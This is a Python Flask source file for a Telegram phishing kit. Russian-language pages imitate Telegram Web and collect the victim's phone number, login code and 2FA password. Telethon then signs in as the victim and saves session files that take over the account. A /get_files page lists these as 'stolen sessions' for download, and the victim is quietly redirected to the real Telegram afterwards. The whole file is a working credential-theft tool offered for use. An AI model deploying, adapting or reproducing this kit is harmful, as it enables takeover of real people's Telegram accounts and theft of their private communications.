# language: Python, file: app.py, target: Render.com, Python 3.14+
import asyncio
import os
import threading
from flask import Flask, request, render_template_string
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"

app = Flask(__name__)
clients = {}

def run_async(coro):
    result = None
    exception = None
    def target():
        nonlocal result, exception
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            result = loop.run_until_complete(coro)
        except Exception as e:
            exception = e
        finally:
            loop.close()
    thread = threading.Thread(target=target)
    thread.start()
    thread.join()
    if exception:
        raise exception
    return result

# --- HTML ШАБЛОНЫ ---
HTML_FORM = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Telegram Web</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: #f4f4f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { background: #fff; padding: 30px; border-radius: 10px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); width: 100%; max-width: 360px; text-align: center; }
        .logo { font-size: 48px; color: #2AABEE; margin-bottom: 20px; }
        h1 { font-size: 20px; color: #333; margin-bottom: 10px; }
        p { color: #707579; font-size: 14px; margin-bottom: 20px; }
        input { width: 100%; padding: 12px; margin-bottom: 15px; border: 1px solid #ccc; border-radius: 6px; box-sizing: border-box; font-size: 16px; }
        button { width: 100%; padding: 12px; background: #2AABEE; color: #fff; border: none; border-radius: 6px; font-size: 16px; cursor: pointer; }
        .error { color: red; font-size: 14px; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">✈️</div>
        <h1>Войдите в Telegram</h1>
        <p>Пожалуйста, введите номер телефона.</p>
        <form method="POST">
            <input type="text" name="phone" placeholder="+7 999 123-45-67" required>
            <button type="submit">Далее</button>
        </form>
        {% if error %}<div class="error">{{ error }}</div>{% endif %}
    </div>
</body>
</html>
"""

HTML_CODE = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Telegram Web</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: #f4f4f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { background: #fff; padding: 30px; border-radius: 10px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); width: 100%; max-width: 360px; text-align: center; }
        .logo { font-size: 48px; color: #2AABEE; margin-bottom: 20px; }
        h1 { font-size: 20px; color: #333; margin-bottom: 10px; }
        p { color: #707579; font-size: 14px; margin-bottom: 20px; }
        input { width: 100%; padding: 12px; margin-bottom: 15px; border: 1px solid #ccc; border-radius: 6px; box-sizing: border-box; font-size: 16px; text-align: center; letter-spacing: 4px; }
        button { width: 100%; padding: 12px; background: #2AABEE; color: #fff; border: none; border-radius: 6px; font-size: 16px; cursor: pointer; }
        .error { color: red; font-size: 14px; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">✈️</div>
        <h1>Введите код</h1>
        <p>Мы отправили код на ваш номер. Введите его ниже.</p>
        <form method="POST" action="/code">
            <input type="text" name="code" placeholder="12345" required>
            <input type="hidden" name="phone_hidden" value="{{ phone }}">
            <button type="submit">Войти</button>
        </form>
        {% if error %}<div class="error">{{ error }}</div>{% endif %}
    </div>
</body>
</html>
"""

HTML_PASSWORD = """
<!DOCTYPE html>
<html lang="ru">
<head><meta charset="UTF-8"><title>Telegram</title></head>
<body style="text-align:center; margin-top:50px; font-family:sans-serif;">
    <h2>Включен облачный пароль</h2>
    <form method="POST" action="/password">
        <input type="hidden" name="phone_hidden" value="{{ phone }}">
        <input type="password" name="password" placeholder="Пароль 2FA" required style="padding:10px; font-size:16px;">
        <button type="submit" style="padding:10px; font-size:16px;">Войти</button>
    </form>
</body>
</html>
"""

@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        phone = request.form.get("phone", "").replace(" ", "")
        if not phone.startswith("+"): phone = "+" + phone
        session_path = f"session_{phone.replace('+','')}.session"
        
        async def start_login():
            client = TelegramClient(session_path, API_ID, API_HASH)
            await client.connect()
            # Проверяем, нет ли уже активной сессии (если жертва обновила страницу)
            if not await client.is_user_authorized():
                sent_code = await client.send_code_request(phone)
                return client, sent_code.phone_code_hash
            return client, None
        
        try:
            client, p_hash = run_async(start_login())
            if p_hash is None:
                # Если уже авторизован (такое бывает при перезагрузке)
                 return "<script>window.location.href='https://web.telegram.org';</script>"
                 
            clients[phone] = {"client": client, "hash": p_hash, "session_path": session_path}
            return render_template_string(HTML_CODE, phone=phone)
        except Exception as e:
            return render_template_string(HTML_FORM, error=f"Ошибка: {e}")
    return render_template_string(HTML_FORM)

@app.route("/code", methods=["POST"])
def code():
    phone = request.form.get("phone_hidden")
    if not phone: return "Ошибка: сессия не найдена."
    code = request.form.get("code", "").replace(" ", "")
    
    # Если сервер перезапустился, clients[phone] может быть пустым.
    # Мы восстанавливаем клиент из файла .session
    if phone not in clients:
        session_path = f"session_{phone.replace('+','')}.session"
        client = TelegramClient(session_path, API_ID, API_HASH)
        run_async(client.connect())
        # Хэш кода мы уже не знаем, но Telethon попробует авторизоваться по сессии
        clients[phone] = {"client": client, "hash": None, "session_path": session_path}
    
    data = clients[phone]
    
    async def finish_login():
        try:
            if data["hash"]:
                await data["client"].sign_in(phone, code, phone_code_hash=data["hash"])
            else:
                await data["client"].sign_in(phone, code)
            return await data["client"].get_me()
        except SessionPasswordNeededError:
            return "2FA"
        except Exception as e:
            return str(e)

    result = run_async(finish_login())
    
    if result == "2FA":
        return render_template_string(HTML_PASSWORD, phone=phone)
    elif isinstance(result, str):
        # Выводим точную ошибку из Telegram для отладки
        return render_template_string(HTML_CODE, error=f"Ошибка: {result}", phone=phone)
    else:
        print(f"[+] Сессия успешно создана: {data['session_path']}")
        clients.pop(phone, None)
        return "<script>window.location.href='https://web.telegram.org';</script>"

@app.route("/password", methods=["POST"])
def password():
    phone = request.form.get("phone_hidden")
    if not phone: return "Ошибка"
    password = request.form.get("password", "")
    
    if phone not in clients:
        return "Ошибка: сессия истекла. Начните заново."
        
    data = clients[phone]
    
    async def finish_2fa():
        try:
            await data["client"].sign_in(password=password)
            return await data["client"].get_me()
        except Exception as e:
            return str(e)

    result = run_async(finish_2fa())
    if isinstance(result, str):
        return render_template_string(HTML_PASSWORD, error=f"Ошибка: {result}", phone=phone)
    else:
        print(f"[+] Сессия успешно создана (2FA): {data['session_path']}")
        clients.pop(phone, None)
        return "<h1>Успешный вход</h1><script>setTimeout(()=>window.location.href='https://web.telegram.org', 2000);</script>"

@app.route("/get_files")
def get_files():
    files = [f for f in os.listdir('.') if f.endswith('.session')]
    if not files:
        return "<h1>Файлов пока нет.</h1>"
    html = "<h1>Украденные сессии:</h1>"
    for f in files:
        html += f'<p><a href="/download/{f}">{f}</a></p>'
    return html

@app.route("/download/<filename>")
def download_file(filename):
    from flask import send_file
    try:
        return send_file(filename, as_attachment=True)
    except Exception:
        return "Файл не найден"

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port)
